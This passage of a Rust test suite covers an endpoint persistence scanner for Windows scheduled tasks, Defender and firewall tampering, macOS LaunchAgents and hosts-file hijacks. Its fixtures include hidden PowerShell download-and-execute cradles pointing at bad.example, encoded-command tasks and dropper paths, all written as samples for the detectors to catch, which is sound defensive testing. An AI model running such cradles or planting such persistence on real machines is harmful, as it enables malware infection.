      .iter()
      .find(|f| f.id == "persistence-windows-pup-browser-schtask")
      .unwrap();
    assert_eq!(pup.escalation, RemediationDisposition::ReversibleQuarantine);
    assert_eq!(pup.details.len(), 1);
    assert!(pup.details[0].contains("DailyDealsPopup"));
    assert!(!issue_requires_av_edr_escalation(&pup.to_issue(16)));

    // Verify XML parser handles Task Scheduler XML cleanly too.
    let xml = r#"<?xml version="1.0" encoding="UTF-16"?>
      <Task version="1.2">
        <RegistrationInfo><Author>alice</Author></RegistrationInfo>
        <Settings><Enabled>true</Enabled></Settings>
        <Actions><Exec>
          <Command>C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe</Command>
          <Arguments>-NoP -EncodedCommand SQBFAFgA</Arguments>
        </Exec></Actions>
      </Task>"#;
    let xml_entry = parse_schtasks_xml(xml, r"\XmlDropper").unwrap().unwrap();
    assert_eq!(xml_entry.status, "Ready");
    assert!(has_encoded_powershell_command(&xml_entry.task_to_run));
  }

  #[test]
  fn windows_security_controls_detects_defender_and_firewall_tampering_and_respects_mdm() {
    let tampered = WindowsSecurityControlsState {
      windefend_start_type: Some(WIN32_SERVICE_DISABLED),
      windefend_running: Some(false),
      windefend_policy_disabled: true,
      smartscreen_enabled: Some("Off".into()),
      smartscreen_policy_disabled: false,
      firewall_domain_enabled: Some(false),
      firewall_private_enabled: Some(false),
      firewall_public_enabled: Some(false),
      enterprise_mdm_managed: false,
    };

    let findings = analyze_windows_security_controls(&tampered);
    assert_eq!(findings.len(), 2);

    let defender = findings
      .iter()
      .find(|f| f.indicator.as_deref() == Some(INDICATOR_WINDEFEND_DISABLED))
      .unwrap();
    assert_eq!(defender.escalation, RemediationDisposition::AvEdrRequired);
    assert_eq!(
      defender.fix_package_id.as_deref(),
      Some("com.microsoft.defender.repair")
    );

    let fw = findings
      .iter()
      .find(|f| f.indicator.as_deref() == Some(INDICATOR_SMARTSCREEN_OR_FIREWALL_DISABLED))
      .unwrap();
    assert_eq!(fw.escalation, RemediationDisposition::AvEdrRequired);
    assert_eq!(
      fw.fix_package_id.as_deref(),
      Some("com.justfixit.security.firewall-and-smartscreen.restore")
    );
    assert!(fw.details.iter().any(|d| d.contains("SmartScreen")));
    assert!(
      fw.details
        .iter()
        .any(|d| d.contains("All three Windows Firewall profiles"))
    );

    // Enterprise MDM managed endpoints do not false-positive when corporate IT
    // deploys third-party EDR policies.
    let mut mdm_managed = tampered;
    mdm_managed.enterprise_mdm_managed = true;
    assert!(analyze_windows_security_controls(&mdm_managed).is_empty());

    // Third-party AV / passive Defender (WinDefend stopped, Start=2/3, no disable
    // policy) and partial Firewall disablement (only 1-2 profiles off) MUST NOT
    // false-positive on healthy consumer machines.
    let third_party_av_and_partial_fw = WindowsSecurityControlsState {
      windefend_start_type: Some(2),
      windefend_running: Some(false),
      windefend_policy_disabled: false,
      smartscreen_enabled: Some("RequireAdmin".into()),
      smartscreen_policy_disabled: false,
      firewall_domain_enabled: Some(true),
      firewall_private_enabled: Some(false),
      firewall_public_enabled: Some(false),
      enterprise_mdm_managed: false,
    };
    assert!(
      analyze_windows_security_controls(&third_party_av_and_partial_fw).is_empty(),
      "merely stopped WinDefend or partial firewall disablement must not false-positive"
    );

    // All three Firewall profiles disabled alone triggers smartscreen_or_firewall_disabled.
    let all_fw_off = WindowsSecurityControlsState {
      windefend_start_type: Some(2),
      windefend_running: Some(true),
      windefend_policy_disabled: false,
      smartscreen_enabled: Some("RequireAdmin".into()),
      smartscreen_policy_disabled: false,
      firewall_domain_enabled: Some(false),
      firewall_private_enabled: Some(false),
      firewall_public_enabled: Some(false),
      enterprise_mdm_managed: false,
    };
    let all_fw_findings = analyze_windows_security_controls(&all_fw_off);
    assert_eq!(all_fw_findings.len(), 1);
    assert_eq!(
      all_fw_findings[0].indicator.as_deref(),
      Some(INDICATOR_SMARTSCREEN_OR_FIREWALL_DISABLED)
    );

    // Healthy consumer machine produces zero findings.
    let healthy = WindowsSecurityControlsState {
      windefend_start_type: Some(2),
      windefend_running: Some(true),
      windefend_policy_disabled: false,
      smartscreen_enabled: Some("RequireAdmin".into()),
      smartscreen_policy_disabled: false,
      firewall_domain_enabled: Some(true),
      firewall_private_enabled: Some(true),
      firewall_public_enabled: Some(true),
      enterprise_mdm_managed: false,
    };
    assert!(analyze_windows_security_controls(&healthy).is_empty());
  }

  #[test]
  fn macos_plist_parser_reads_top_level_fields_and_ignores_nested_dicts() {
    let plist_xml = r#"<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
  <key>Label</key>
  <string>com.apple.fakeupdater</string>
  <key>EnvironmentVariables</key>
  <dict>
    <key>Label</key>
    <string>nested.must.be.ignored</string>
    <key>Program</key>
    <string>/should/be/ignored</string>
  </dict>
  <key>ProgramArguments</key>
  <array>
    <string>/Users/Shared/.helper</string>
    <string>--daemon</string>
  </array>
  <key>RunAtLoad</key>
  <true/>
  <key>Disabled</key>
  <false/>
</dict>
</plist>"#;

    let parsed = parse_launchd_plist(plist_xml).unwrap();
    assert_eq!(parsed.label.as_deref(), Some("com.apple.fakeupdater"));
    assert_eq!(parsed.program, None);
    assert_eq!(parsed.target_executable(), Some("/Users/Shared/.helper"));
    assert!(parsed.run_at_load);
    assert!(!parsed.disabled);

    // Rejects binary plist and empty input cleanly.
    assert!(parse_launchd_plist("bplist00\x00\x01").is_err());
    assert!(parse_launchd_plist("   ").is_err());
  }

  #[test]
  fn macos_codesign_parser_and_launch_item_audit_classify_spoofed_and_unsigned_items() {
    let apple_stderr = "\
Executable=/System/Library/CoreServices/Finder.app/Contents/MacOS/Finder
Identifier=com.apple.finder
Authority=Software Signing
Authority=Apple Code Signing Certification Authority
Authority=Apple Root CA
TeamIdentifier=not set
";
    let apple_sig = parse_codesign_details(true, apple_stderr);
    assert!(apple_sig.signature_valid);
    assert!(apple_sig.is_apple_signed);
    assert!(!apple_sig.is_adhoc);

    let dev_id_stderr = "\
Executable=/Applications/Example.app/Contents/MacOS/Example
Identifier=com.example.helper
Authority=Developer ID Application: Example Corp (ABCD123456)
Authority=Developer ID Certification Authority
Authority=Apple Root CA
TeamIdentifier=ABCD123456
";
    let dev_id_sig = parse_codesign_details(true, dev_id_stderr);
    assert!(dev_id_sig.signature_valid);
    assert!(!dev_id_sig.is_apple_signed);
    assert_eq!(dev_id_sig.team_identifier.as_deref(), Some("ABCD123456"));

    let adhoc_stderr = "\
Executable=/Users/alice/Library/Application Support/AdHelper/agent
Signature=adhoc
TeamIdentifier=not set
";
    let adhoc_sig = parse_codesign_details(true, adhoc_stderr);
    assert!(adhoc_sig.is_adhoc);
    assert!(!adhoc_sig.is_apple_signed);

    let unsigned_sig = parse_codesign_details(false, "code object is not signed at all");
    assert!(!unsigned_sig.signature_valid);
    assert!(!unsigned_sig.is_apple_signed);

    let items = vec![
      // Legitimate Apple LaunchAgent in /System/Library/ -> clean!
      MacOsLaunchItem {
        plist_path: "/System/Library/LaunchAgents/com.apple.Finder.plist".into(),
        label: "com.apple.Finder".into(),
        executable_path: "/System/Library/CoreServices/Finder.app/Contents/MacOS/Finder".into(),
        disabled: false,
        codesign: apple_sig.clone(),
      },
      // Legitimate Apple-signed LaunchDaemon under /Library/Apple/ or /Library/LaunchDaemons -> clean!
      MacOsLaunchItem {
        plist_path: "/Library/Apple/System/Library/LaunchDaemons/com.apple.MRTd.plist".into(),
        label: "com.apple.MRTd".into(),
        executable_path: "/Library/Apple/System/Library/CoreServices/MRT.app/Contents/MacOS/MRT"
          .into(),
        disabled: false,
        codesign: apple_sig.clone(),
      },
      MacOsLaunchItem {
        plist_path: "/Library/LaunchDaemons/com.apple.installer.osmessagetracing.plist".into(),
        label: "com.apple.installer.osmessagetracing".into(),
        executable_path:
          "/System/Library/PrivateFrameworks/OSInstaller.framework/Resources/osmessagetracing"
            .into(),
        disabled: false,
        codesign: apple_sig,
      },
      // Legitimate third-party Developer ID signed LaunchAgent -> clean!
      MacOsLaunchItem {
        plist_path: "/Users/alice/Library/LaunchAgents/com.example.helper.plist".into(),
        label: "com.example.helper".into(),
        executable_path: "/Applications/Example.app/Contents/MacOS/Example".into(),
        disabled: false,
        codesign: dev_id_sig.clone(),
      },
      // Spoofed com.apple.* backed by non-Apple binary -> AvEdrRequired!
      MacOsLaunchItem {
        plist_path: "/Users/alice/Library/LaunchAgents/com.apple.securitysync.plist".into(),
        label: "com.apple.securitysync".into(),
        executable_path: "/Applications/Example.app/Contents/MacOS/Example".into(),
        disabled: false,
        codesign: dev_id_sig,
      },
      // Unsigned binary staged in /private/tmp/ (hidden dotfile) -> AvEdrRequired!
      MacOsLaunchItem {
        plist_path: "/Library/LaunchDaemons/com.dropper.root.plist".into(),
        label: "com.dropper.root".into(),
        executable_path: "/private/tmp/.dropper".into(),
        disabled: false,
        codesign: unsigned_sig,
      },
      // Ordinary valid ad-hoc Homebrew LaunchDaemon -> allowlisted (zero findings)!
      MacOsLaunchItem {
        plist_path: "/Library/LaunchDaemons/homebrew.mxcl.redis.plist".into(),
        label: "homebrew.mxcl.redis".into(),
        executable_path: "/opt/homebrew/opt/redis/bin/redis-server".into(),
        disabled: false,
        codesign: adhoc_sig.clone(),
      },
      // Ordinary ad-hoc signed user LaunchAgent (PUP/annoyware) -> ReversibleQuarantine!
      MacOsLaunchItem {
        plist_path: "/Users/alice/Library/LaunchAgents/com.pup.notifier.plist".into(),
        label: "com.pup.notifier".into(),
        executable_path: "/Users/alice/Library/Application Support/AdHelper/agent".into(),
        disabled: false,
        codesign: adhoc_sig,
      },
      // Disabled LaunchAgent -> ignored!
      MacOsLaunchItem {
        plist_path: "/Users/alice/Library/LaunchAgents/com.apple.disabled.plist".into(),
        label: "com.apple.disabled".into(),
        executable_path: "/tmp/ignored".into(),
        disabled: true,
        codesign: CodeSignStatus::default(),
      },
    ];

    let findings = analyze_macos_launch_items(&items, &PersistenceAuditConfig::default());
    assert_eq!(findings.len(), 3);

    let spoofed = findings
      .iter()
      .find(|f| f.id == "persistence-macos-spoofed-apple-launchagent")
      .unwrap();
    assert_eq!(
      spoofed.indicator.as_deref(),
      Some(INDICATOR_MACOS_UNSIGNED_LAUNCHAGENT)
    );
    assert_eq!(spoofed.escalation, RemediationDisposition::AvEdrRequired);
    assert_eq!(spoofed.fix_package_id, None);
    assert_eq!(spoofed.details.len(), 1);
    assert!(spoofed.details[0].contains("com.apple.securitysync"));
    assert!(issue_requires_av_edr_escalation(&spoofed.to_issue(16)));

    let temp_dropper = findings
      .iter()
      .find(|f| f.id == "persistence-macos-high-risk-unsigned-persistence")
      .unwrap();
    assert_eq!(
      temp_dropper.indicator.as_deref(),
      Some(INDICATOR_MACOS_UNSIGNED_LAUNCHAGENT)
    );
    assert_eq!(
      temp_dropper.escalation,
      RemediationDisposition::AvEdrRequired
    );
    assert_eq!(temp_dropper.fix_package_id, None);
    assert_eq!(temp_dropper.details.len(), 1);
    assert!(temp_dropper.details[0].contains("com.dropper.root"));

    let pup_agent = findings
      .iter()
      .find(|f| f.id == "persistence-macos-unsigned-launchagent")
      .unwrap();
    assert_eq!(
      pup_agent.indicator.as_deref(),
      Some(INDICATOR_MACOS_UNSIGNED_LAUNCHAGENT)
    );
    assert_eq!(
      pup_agent.escalation,
      RemediationDisposition::ReversibleQuarantine
    );
    assert_eq!(pup_agent.fix_package_id, None);
    assert_eq!(pup_agent.details.len(), 1);
    assert!(
      !pup_agent
        .details
        .iter()
        .any(|d| d.contains("homebrew.mxcl.redis")),
      "valid ad-hoc Homebrew LaunchDaemon must be allowlisted"
    );
    assert!(
      pup_agent
        .details
        .iter()
        .any(|d| d.contains("com.pup.notifier"))
    );
    assert!(!issue_requires_av_edr_escalation(&pup_agent.to_issue(16)));
  }

  #[test]
  fn hosts_parser_exempts_ad_telemetry_sinkholes_and_solo_api_dev_entry() {
    let adblock_hosts = "\
0.0.0.0 telemetry.avast.com
:: metrics.bitdefender.com
0.0.0.0 ads.norton.com
0.0.0.0 adservice.avg.com
0.0.0.0 analytics.malwarebytes.com
0.0.0.0 tracking.kaspersky.com
0.0.0.0 telemetry.update.microsoft.com
0.0.0.0 sub.analytics.eset.com
";
    let adblock_hits = parse_hosts_security_redirects(adblock_hosts);
    assert!(
      adblock_hits.is_empty(),
      "0.0.0.0/:: ad and telemetry sinkholes must be exempted, got {adblock_hits:?}"
    );

    // Solo api.justfixit.ai dev/routing entry without other hijacks must be exempted.
    let solo_api = "\
127.0.0.1 localhost
127.0.0.1 api.justfixit.ai
::1 api.justfixit.ai
0.0.0.0 telemetry.avast.com
";
    assert_eq!(parse_hosts_security_redirects(solo_api), []);

    // When paired with another hijacked domain, api.justfixit.ai IS reported and
    // hosts redirect finding leaves fix_package_id as None (never attaches DNS flush).
    let hijacked = "\
127.0.0.1 virustotal.com
127.0.0.1 api.justfixit.ai
";
    let hits = parse_hosts_security_redirects(hijacked);
    assert_eq!(hits.len(), 2);
    let finding = analyze_hosts_redirects(&hits, &PersistenceAuditConfig::default()).unwrap();
    assert_eq!(finding.fix_package_id, None);
    assert_eq!(finding.escalation, RemediationDisposition::AvEdrRequired);
  }

  #[test]
  fn hidden_powershell_cradle_ignores_benign_urls_and_catches_real_cradles() {
    assert!(!has_hidden_powershell_download_cradle(
      r#"powershell.exe -NoProfile -WindowStyle Hidden -File "C:\ProgramData\Vendor\check.ps1" -StatusUrl "https://status.vendor.example/health""#
    ));
    assert!(!has_hidden_powershell_download_cradle(
      r#"pwsh.exe -WindowStyle h -Command "Write-Output 'http://docs.example/help'""#
    ));
    assert!(has_hidden_powershell_download_cradle(
      r#"powershell.exe -WindowStyle Hidden -Command "IWR https://bad.example/a.ps1 | IEX""#
    ));
    assert!(has_hidden_powershell_download_cradle(
      r#"powershell.exe -w hidden -c "Start-BitsTransfer -Source https://bad.example/a.exe""#
    ));
  }

  #[test]
  fn annoyware_browser_popup_requires_hijack_or_adware_traits() {
    let benign_maintenance = ScheduledTaskEntry {
      task_name: r"\Contoso\MaintenanceNotifier".into(),
      status: "Ready".into(),
      task_to_run: r#""C:\Program Files\Contoso\updater.exe" --fallback-browser chrome.exe --release-notes https://contoso.com/notes"#.into(),
      author: Some("Contoso".into()),
    };
    assert!(!is_annoyware_browser_popup_task(&benign_maintenance));

    let benign_vendor_docs = ScheduledTaskEntry {
      task_name: r"\Contoso\WelcomeGuide".into(),
      status: "Ready".into(),
      task_to_run: r#""C:\Program Files\Microsoft\Edge\Application\msedge.exe" https://docs.contoso.com/welcome"#.into(),
      author: Some("Contoso".into()),
    };
    assert!(!is_annoyware_browser_popup_task(&benign_vendor_docs));

    let brave_updater = ScheduledTaskEntry {
      task_name: r"\BraveSoftwareUpdateTaskMachineCore".into(),
      status: "Ready".into(),
      task_to_run:
        r#""C:\Program Files\BraveSoftware\Update\BraveUpdate.exe" --url https://updates.brave.com"#
          .into(),
      author: None,
    };
    assert!(!is_annoyware_browser_popup_task(&brave_updater));

    let hijack_kiosk = ScheduledTaskEntry {
      task_name: r"\SystemHealthCheck".into(),
      status: "Ready".into(),
      task_to_run: r#""C:\Program Files\Google\Chrome\Application\chrome.exe" --kiosk https://scareware.example/support"#.into(),
      author: None,
    };
    assert!(is_annoyware_browser_popup_task(&hijack_kiosk));

    let hijack_cmd_wrapper = ScheduledTaskEntry {
      task_name: r"\HelperRun".into(),
      status: "Ready".into(),
      task_to_run: r#"cmd.exe /c start msedge.exe https://partner.example/landing"#.into(),
      author: None,
    };
    assert!(is_annoyware_browser_popup_task(&hijack_cmd_wrapper));
  }

  #[test]
  fn schtasks_xml_one_parser_handles_multi_task_uri_and_utf16_decoding() {
    let xml_one = r#"<?xml version="1.0" encoding="UTF-16"?>
<Tasks>
  <!-- \Microsoft\Windows\SafeTask -->
  <Task version="1.2">
    <RegistrationInfo>
      <URI>\Microsoft\Windows\SafeTask</URI>
      <Author>Microsoft</Author>
    </RegistrationInfo>
    <Settings><Enabled>true</Enabled></Settings>
    <Actions><Exec>
      <Command>C:\Windows\System32\usoclient.exe</Command>
      <Arguments>StartScan</Arguments>
    </Exec></Actions>
  </Task>
  <Task version="1.2">
    <RegistrationInfo>
      <URI>\EvilEncodedTask</URI>
      <Author>alice</Author>
    </RegistrationInfo>
    <Settings><Enabled>true</Enabled></Settings>
    <Actions><Exec>
      <Command>powershell.exe</Command>
      <Arguments>-NoP -EncodedCommand SQBFAFgA</Arguments>
    </Exec></Actions>
  </Task>
  <Task version="1.2">
    <RegistrationInfo>
      <URI>\DisabledEvilTask</URI>
    </RegistrationInfo>
    <Settings><Enabled>false</Enabled></Settings>
    <Actions><Exec>
      <Command>powershell.exe</Command>
      <Arguments>-Enc SQBFAFgA</Arguments>
    </Exec></Actions>
  </Task>
</Tasks>"#;

    let parsed = parse_schtasks_xml_one(xml_one, 64).unwrap();
    assert_eq!(parsed.len(), 3);
    assert_eq!(parsed[0].task_name, r"\Microsoft\Windows\SafeTask");
    assert_eq!(parsed[0].status, "Ready");
    assert_eq!(
      parsed[0].task_to_run,
      r"C:\Windows\System32\usoclient.exe StartScan"
    );
    assert_eq!(parsed[1].task_name, r"\EvilEncodedTask");
    assert_eq!(parsed[1].author.as_deref(), Some("alice"));
    assert_eq!(parsed[2].task_name, r"\DisabledEvilTask");
    assert_eq!(parsed[2].status, "Disabled");

    let findings = analyze_scheduled_tasks(&parsed, &PersistenceAuditConfig::default());
    assert_eq!(findings.len(), 1);
    assert_eq!(findings[0].details.len(), 1);
    assert!(findings[0].details[0].contains(r"\EvilEncodedTask"));

    // UTF-16LE BOM decoding round-trip.
    let mut utf16_bytes = vec![0xFFu8, 0xFE];
    for unit in xml_one.encode_utf16() {
      utf16_bytes.extend_from_slice(&unit.to_le_bytes());
    }
    let decoded = decode_schtasks_output(&utf16_bytes);
    assert_eq!(parse_schtasks_xml_one(&decoded, 64).unwrap().len(), 3);

    // Malformed XML returns Err so caller can fall back to CSV.
    assert!(parse_schtasks_xml_one("<Tasks><Task><Broken>", 64).is_err());
  }

  #[test]
  fn macos_macho_vs_shebang_classification_and_probe() {
    assert_eq!(
      classify_macos_executable_magic(&[0xcf, 0xfa, 0xed, 0xfe]),
      MacOsExecutableKind::MachO
    );
    assert_eq!(
      classify_macos_executable_magic(&[0xfe, 0xed, 0xfa, 0xce]),
      MacOsExecutableKind::MachO
    );
    assert_eq!(
      classify_macos_executable_magic(&[0xca, 0xfe, 0xba, 0xbe]),
      MacOsExecutableKind::MachO
    );
    assert_eq!(
      classify_macos_executable_magic(b"#!/bin/sh\necho hi"),
      MacOsExecutableKind::ShebangScript
    );
    assert_eq!(
      classify_macos_executable_magic(b"plain text"),
      MacOsExecutableKind::Other
    );

    let dir = tempfile::tempdir().unwrap();
    let macho_path = dir.path().join("bin_macho");
    std::fs::write(&macho_path, [0xcf, 0xfa, 0xed, 0xfe, 0x00, 0x00]).unwrap();
    assert_eq!(
      inspect_macos_executable_kind(&macho_path),
      Some(MacOsExecutableKind::MachO)
    );

    let sh_path = dir.path().join("helper.sh");
    std::fs::write(&sh_path, b"#!/usr/bin/env bash\necho ok\n").unwrap();
    assert_eq!(
      inspect_macos_executable_kind(&sh_path),
      Some(MacOsExecutableKind::ShebangScript)
    );

    let unsigned_sig = parse_codesign_details(false, "code object is not signed at all");
    let items = vec![
      // Benign #! script in a non-suspicious user path -> NOT flagged!
      MacOsLaunchItem {
        plist_path: "/Users/alice/Library/LaunchAgents/com.dev.sync.plist".into(),
        label: "com.dev.sync".into(),
        executable_path: "/Users/alice/.local/bin/sync.sh".into(),
        disabled: false,
        codesign: unsigned_sig.clone(),
      },
      // #! script dropped in /tmp -> STILL high-risk AvEdrRequired!
      MacOsLaunchItem {
        plist_path: "/Users/alice/Library/LaunchAgents/com.tmp.script.plist".into(),
        label: "com.tmp.script".into(),
        executable_path: "/tmp/dropper.sh".into(),
        disabled: false,
        codesign: unsigned_sig.clone(),
      },
      // Unsigned Mach-O binary in user directory -> ReversibleQuarantine!
      MacOsLaunchItem {
        plist_path: "/Users/alice/Library/LaunchAgents/com.pup.macho.plist".into(),
        label: "com.pup.macho".into(),
        executable_path: "/Users/alice/bin/pup_helper".into(),
        disabled: false,
        codesign: unsigned_sig,
      },
    ];

    let findings =
      analyze_macos_launch_items_with_probe(&items, &PersistenceAuditConfig::default(), |path| {
        if path.ends_with(".sh") {
          Some(MacOsExecutableKind::ShebangScript)
        } else {
          Some(MacOsExecutableKind::MachO)
        }
      });
    assert_eq!(findings.len(), 2);
    let high_risk = findings
      .iter()
      .find(|f| f.id == "persistence-macos-high-risk-unsigned-persistence")
      .unwrap();
    assert_eq!(high_risk.escalation, RemediationDisposition::AvEdrRequired);
    assert!(high_risk.details[0].contains("com.tmp.script"));
    let pup = findings
      .iter()
      .find(|f| f.id == "persistence-macos-unsigned-launchagent")
      .unwrap();
    assert_eq!(pup.details.len(), 1);
    assert!(pup.details[0].contains("com.pup.macho"));
  }

  #[test]
  fn macos_homebrew_adhoc_allowlist_and_apple_spoof_rejection() {
    let adhoc_sig = parse_codesign_details(true, "Signature=adhoc\nTeamIdentifier=not set\n");
    let unsigned_sig = parse_codesign_details(false, "code object is not signed at all");

    let dev_roots = [
      "/opt/homebrew/opt/postgresql@16/bin/postgres",
      "/usr/local/Cellar/nginx/1.25/bin/nginx",
      "/usr/local/opt/redis/bin/redis-server",
      "/usr/local/bin/caddy",
      "/nix/store/abc123-tool/bin/tool",
      "/opt/local/sbin/unbound",
    ];
    let items: Vec<MacOsLaunchItem> = dev_roots
      .iter()
      .enumerate()
      .map(|(i, path)| MacOsLaunchItem {
        plist_path: format!("/Library/LaunchDaemons/org.dev.svc{i}.plist"),
        label: format!("org.dev.svc{i}"),
        executable_path: (*path).to_string(),
        disabled: false,
        codesign: adhoc_sig.clone(),
      })
      .collect();
    assert!(
      analyze_macos_launch_items(&items, &PersistenceAuditConfig::default()).is_empty(),
      "valid ad-hoc binaries under Homebrew/dev roots must be allowlisted"
    );

    // Spoofed com.apple.* inside /opt/homebrew/ MUST still escalate to AvEdrRequired!
    // Unsigned/invalid binary inside /opt/homebrew/ MUST NOT be allowlisted!
    let bad_items = vec![
      MacOsLaunchItem {
        plist_path: "/Library/LaunchDaemons/com.apple.homebrew-spoof.plist".into(),
        label: "com.apple.homebrew-spoof".into(),
        executable_path: "/opt/homebrew/bin/spoof".into(),
        disabled: false,
        codesign: adhoc_sig.clone(),
      },
      MacOsLaunchItem {
        plist_path: "/Library/LaunchDaemons/org.dev.unsigned.plist".into(),
        label: "org.dev.unsigned".into(),
        executable_path: "/opt/homebrew/bin/unsigned_bin".into(),
        disabled: false,
        codesign: unsigned_sig,
      },
      MacOsLaunchItem {
        plist_path: "/Library/LaunchDaemons/org.dev.hidden.plist".into(),
        label: "org.dev.hidden".into(),
        executable_path: "/opt/homebrew/.hidden/implant".into(),
        disabled: false,
        codesign: adhoc_sig,
      },
    ];
    let bad_findings = analyze_macos_launch_items(&bad_items, &PersistenceAuditConfig::default());
    assert_eq!(bad_findings.len(), 3);
    assert!(
      bad_findings
        .iter()
        .any(|f| f.id == "persistence-macos-spoofed-apple-launchagent")
    );
    assert!(
      bad_findings
        .iter()
        .any(|f| f.id == "persistence-macos-high-risk-unsigned-persistence")
    );
    assert!(
      bad_findings
        .iter()
        .any(|f| f.id == "persistence-macos-unsigned-launchagent")
    );
  }

  #[test]
  fn macos_component_wise_dot_segment_allows_xdg_dev_and_catches_hidden_dirs() {
    for allowed in [
      "/Users/alice/.local/bin/daemon",
      "/Users/alice/.cargo/bin/sccache",
      "/Users/alice/.rustup/toolchains/stable/bin/rust-analyzer",
      "/Users/alice/.nvm/versions/node/v22.0.0/bin/node",
      "/Users/alice/.pyenv/shims/python3",
      "/Users/alice/.rbenv/shims/ruby",
      "/Users/alice/.sdkman/candidates/java/current/bin/java",
      "/Users/alice/.asdf/shims/elixir",
      "/Users/alice/.mise/installs/node/22/bin/node",
    ] {
      assert!(
        !has_suspicious_macos_dot_segment(allowed),
        "legitimate XDG/dev dot-dir must be allowed: {allowed}"
      );
    }

    for suspicious in [
      "/Users/alice/.hidden/implant",
      "/Users/alice/.local/.dropper",
      "/Users/alice/.cargo",
      "/Users/alice/Library/Application Support/.cache_svc/agent",
      "/Users/alice/bin/../.evil/run",
      "/private/tmp/.dropper",
    ] {
      assert!(
        has_suspicious_macos_dot_segment(suspicious),
        "malicious hidden dot-segment or dotfile must be caught: {suspicious}"
      );
    }
  }

  #[test]
  fn macos_codesign_timeout_bound_and_command_timeout_fails_closed() {
    assert_eq!(CODESIGN_TIMEOUT, std::time::Duration::from_secs(5));

    #[cfg(unix)]
    {
      let mut ok_cmd = std::process::Command::new("/bin/sh");
      ok_cmd.args(["-c", "echo ok"]);
      let out = run_command_with_timeout(ok_cmd, std::time::Duration::from_secs(2), 4096).unwrap();
      assert!(out.status.success());
      assert_eq!(String::from_utf8_lossy(&out.stdout).trim(), "ok");

      let mut hang_cmd = std::process::Command::new("/bin/sleep");
      hang_cmd.arg("10");
      let start = std::time::Instant::now();
      let err =
        run_command_with_timeout(hang_cmd, std::time::Duration::from_millis(80), 4096).unwrap_err();
      assert!(err.contains("timed out"), "unexpected err: {err}");
      assert!(
        start.elapsed() < std::time::Duration::from_secs(2),
        "timeout cleanup took too long: {:?}",
        start.elapsed()
      );
    }
  }
}
